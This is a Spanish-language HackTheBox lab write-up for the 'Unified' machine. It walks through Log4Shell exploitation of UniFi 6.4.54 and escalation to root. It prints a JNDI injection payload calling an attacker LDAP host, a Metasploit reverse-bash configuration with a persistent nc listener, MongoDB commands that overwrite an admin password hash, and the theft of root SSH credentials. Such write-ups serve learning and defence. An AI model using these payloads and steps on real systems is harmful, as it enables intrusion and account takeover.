---
tags: [htb, starting-point, tier2, writeup, log4shell, unifi]
platform: HackTheBox
tier: Starting Point - Tier 2
maquina: Unified
os: Linux (Ubuntu)
dificultad: Very Easy
ip: 10.129.219.248
fecha: 2026-08-02
---

# Unified — HTB Starting Point (Tier 2)

## Resumen

Máquina Linux que aloja un **Ubiquiti UniFi Network Application v6.4.54**, vulnerable a **Log4Shell (CVE-2021-44228)** en el endpoint `/api/login`. Se explota con el módulo de Metasploit `exploit/multi/http/ubiquiti_unifi_log4shell` para lograr **RCE** como el usuario de servicio `unifi`. El propio proceso `mongod` (base de datos local de la aplicación, puerto 27117, sin autenticación) almacena en la colección `ace.admin` los usuarios del panel web, incluido `administrator`, con su hash de contraseña en el campo `x_shadow`. Al no poder crackearse, se **sobrescribe directamente ese hash** con uno propio generado en Python (`crypt.crypt`, SHA-512) y se inicia sesión en el panel de administración de UniFi como `administrator`. Desde ahí, la configuración de gestión del sitio (`/api/s/default/get/setting/mgmt`) expone en texto plano las credenciales SSH del propio host (`x_ssh_username` / `x_ssh_password`), reutilizadas para acceder directamente como **root** por SSH.

---

## 1. Reconocimiento

```bash
nmap -Pn -p- --min-rate=5000 -T4 10.129.219.248
nmap -Pn -sV -sC -p22,6789,8080,8443,8843,8880 10.129.219.248
```

| Puerto | Servicio |
|--------|----------|
| 22/tcp | SSH |
| 6789/tcp | (UniFi speedtest/otros) |
| 8080/tcp | HTTP (comunicación con dispositivos) |
| 8443/tcp | HTTPS — panel de administración UniFi Network |
| 8843/tcp | HTTPS-alt (portal de invitados) |
| 8880/tcp | HTTP-alt (portal de invitados) |

```bash
curl -sk https://10.129.219.248:8443/status
```

```json
{"meta":{"rc":"ok","up":true,"server_version":"6.4.54","uuid":"..."}}
```

**UniFi Network Application 6.4.54** — vulnerable a Log4Shell (parcheado en 6.5.54+).

---

## 2. Explotación — Log4Shell (CVE-2021-44228) vía Metasploit

El endpoint `/api/login` procesa el campo `remember` del JSON con Log4j 2, permitiendo inyectar una lookup JNDI:

```json
{"username":"user","password":"pass","remember":"${jndi:ldap://ATCK_IP:PORT/...}","strict":true}
```

Se usa el módulo dedicado de Metasploit, que automatiza la construcción del objeto Java serializado y la entrega vía LDAP:

```
use exploit/multi/http/ubiquiti_unifi_log4shell
set TARGET Unix
set RHOST 10.129.219.248
set RPORT 8443
set SSL true
set SRVHOST <IP_ATACANTE>
set SRVPORT 1389        # puerto LDAP no privilegiado (sin root local)
set LHOST <IP_ATACANTE>
set LPORT 4444
set PAYLOAD cmd/unix/reverse_bash
set DisablePayloadHandler true   # se usa un listener nc externo y persistente
exploit
```

> Nota operativa: la latencia/pérdida de paquetes intermitente del enlace VPN del laboratorio provocaba fallos puntuales ("Failed to trigger the vulnerability") al no recibir respuesta HTTP a tiempo; se resolvió reintentando la entrega. Para mantener una shell estable e independiente del ciclo de vida de `msfconsole`, se montó un listener `nc` persistente respaldado por un FIFO (`mkfifo`), permitiendo enviar comandos entre invocaciones sin volver a disparar el exploit.

```bash
mkfifo nc_in
nohup bash -c "exec 3<>nc_in; nc -lvnp 4444 <nc_in >nc_out.log 2>&1" &
```

Tras la entrega exitosa del payload:

```
uid=999(unifi) gid=999(unifi) groups=999(unifi)
unified
```

RCE confirmada como el usuario de servicio `unifi`.

---

## 3. Flag de usuario

```bash
find / -maxdepth 4 -iname user.txt 2>/dev/null
# /home/michael/user.txt
cat /home/michael/user.txt
```

```
[redactado]
```

---

## 4. Post-explotación — MongoDB local sin autenticación

UniFi Network Application usa una instancia local de MongoDB (base `ace`) sin autenticación, escuchando solo en loopback:

```bash
ps aux | grep mongo
# bin/mongod --dbpath /usr/lib/unifi/data/db --port 27117 --bind_ip 127.0.0.1 ...
```

Como el proceso corre bajo `unifi`, el propio usuario RCE puede conectarse directamente:

```bash
mongo --port 27117 ace --eval 'db.admin.find().forEach(function(d){print(d.name+" | "+d.email+" | "+d.x_shadow)})'
```

```
administrator | administrator@unified.htb | $6$Ry6Vdbse$8enMR5Znxoo...
michael       | michael@unified.htb        | $6$spHwHYVF$mF/VQrMNGSau0...
Seamus        | seamus@unified.htb         | $6$NT.hcX..$aFei35dMy7Ddn...
warren        | warren@unified.htb         | $6$DDOzp/8g$VXE2i.FgQSRJv...
james         | james@unfiied.htb          | $6$ON/tM.23$cp3j11TkOCDVd...
```

Los hashes `x_shadow` son SHA-512crypt (`$6$...`), pero **no dependen de `/etc/shadow` del sistema** — son el almacén de contraseñas propio de la aplicación web UniFi, usados solo para el login del panel `/manage`. `/etc/shadow` real del sistema no es legible por `unifi` (`Permission denied`), por lo que no hay vía directa de `su` con estos hashes aunque se crackeen.

> Se intentó inicialmente crackear el hash de `michael` (patrón de reutilización de contraseña visto en otras máquinas), pero es intencionalmente no crackeable. La vía correcta es distinta: como se tiene **escritura** sobre la colección, se sobrescribe el hash de la cuenta **`administrator`** (super-admin del panel) con uno propio.

---

## 5. Toma de control del panel de administración

Generación de un hash SHA-512crypt propio para una contraseña elegida:

```bash
python3 -c "import crypt; print(crypt.crypt('Password123!', crypt.mksalt(crypt.METHOD_SHA512)))"
```

```
$6$FZFkE7OJjXAJ8gfT$N6F7yvtugWLCImxap9eG8P0JwNL.2/EpZ8F5MaNXmM1UvfyrWqspcms5YnFoeioX2AkzS4fG5PZhxOm0ghdW81
```

Sobrescritura del `x_shadow` de `administrator` vía `mongo`:

```javascript
db.admin.update(
  {name: "administrator"},
  {$set: {x_shadow: "$6$FZFkE7OJjXAJ8gfT$N6F7yvtugWLCImxap9eG8P0JwNL.2/EpZ8F5MaNXmM1UvfyrWqspcms5YnFoeioX2AkzS4fG5PZhxOm0ghdW81"}}
)
```

```
WriteResult({ "nMatched" : 1, "nUpserted" : 0, "nModified" : 1 })
```

Login exitoso en el panel con la nueva contraseña:

```bash
curl -sk -c cookies.txt -X POST https://10.129.219.248:8443/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"administrator","password":"Password123!","strict":true}'
```

```json
{"meta":{"rc":"ok"},"data":[]}
```

---

## 6. Escalada de privilegios — Credenciales SSH del host en la configuración del sitio

Con sesión de super-admin activa, la API de configuración del sitio expone las credenciales SSH configuradas para el propio host (usadas por UniFi para gestión SSH de dispositivos adoptados, incluyendo el propio controlador):

```bash
curl -sk -b cookies.txt "https://10.129.219.248:8443/api/s/default/get/setting/mgmt"
```

```json
{
  "data": [{
    "x_ssh_enabled": true,
    "x_ssh_auth_password_enabled": true,
    "x_ssh_username": "root",
    "x_ssh_password": "NotACrackablePassword4U2022",
    "x_ssh_keys": []
  }]
}
```

Credenciales de **root** en texto plano, directamente reutilizables por SSH:

```bash
ssh root@10.129.219.248
# password: NotACrackablePassword4U2022
```

```
# id
uid=0(root) gid=0(root) groups=0(root)
# hostname
unified
# cat /root/root.txt
[redactado]
```

---

## 7. Flags


Las flags no se publican: son la prueba de resolución de la máquina y compartirlas va contra las reglas de la plataforma.


## 8. Resumen de la cadena de ataque

1. `nmap` → UniFi Network Application 6.4.54 en `:8443` (`/status` filtra la versión)
2. Log4Shell (CVE-2021-44228) en `/api/login` (campo `remember`) → RCE como `unifi` (`exploit/multi/http/ubiquiti_unifi_log4shell`)
3. `user.txt` en `/home/michael/`
4. MongoDB local (`:27117`, sin auth) → colección `ace.admin` con usuarios del panel web y hashes `x_shadow`
5. El hash de `administrator` no es crackeable → se **sobrescribe** con un hash propio (`python3 crypt`) vía `mongo` update
6. Login en el panel `/manage` como `administrator` con la contraseña elegida
7. `GET /api/s/default/get/setting/mgmt` → credenciales SSH del host en texto plano (`root` / `NotACrackablePassword4U2022`)
8. SSH como root → `root.txt`

---

## 9. Lecciones / técnicas clave

- Log4Shell sigue siendo explotable en cualquier aplicación Java que use Log4j 2.x < 2.15 (o < 2.17 para variantes del bypass) y registre datos controlados por el atacante (headers, cuerpo JSON) sin sanitizar — UniFi Network Application es un ejemplo real de esto en producción hasta la versión 6.5.53.
- Cuando un exploit contra un objetivo remoto necesita un callback (LDAP/RMI/HTTP), conviene desacoplar la entrega (msf/nuclei/curl) del listener: un `nc` persistente respaldado por FIFO sobrevive a reintentos y a la finalización del proceso que disparó el exploit, algo especialmente útil en enlaces inestables.
- Las bases de datos de backend (MongoDB, Redis, etc.) que solo confían en el `bind_ip` para "seguridad" son trivialmente accesibles por cualquier proceso local — incluido el propio proceso comprometido por RCE — y su ausencia de autenticación permite lectura **y escritura** arbitraria.
- No todo hash de contraseña filtrado necesita crackearse: si la cuenta que lo posee es alcanzable con permisos de escritura, sobrescribir el hash con uno propio conocido es más rápido y fiable que un ataque de fuerza bruta, especialmente si la contraseña original fue elegida deliberadamente no crackeable.
- Los campos `x_shadow` de la aplicación UniFi son un almacén de credenciales *propio de la aplicación*, independiente de `/etc/shadow` del sistema operativo — no asumir reutilización de contraseñas entre capas sin verificarlo (aquí no existía, a diferencia de Vaccine u Oopsie).
- Funciones legítimas de gestión de dispositivos (aquí, SSH Device Authentication de UniFi) pueden convertirse en un vector de escalada de privilegios cuando almacenan credenciales del propio host en texto plano accesibles desde el panel de administración.
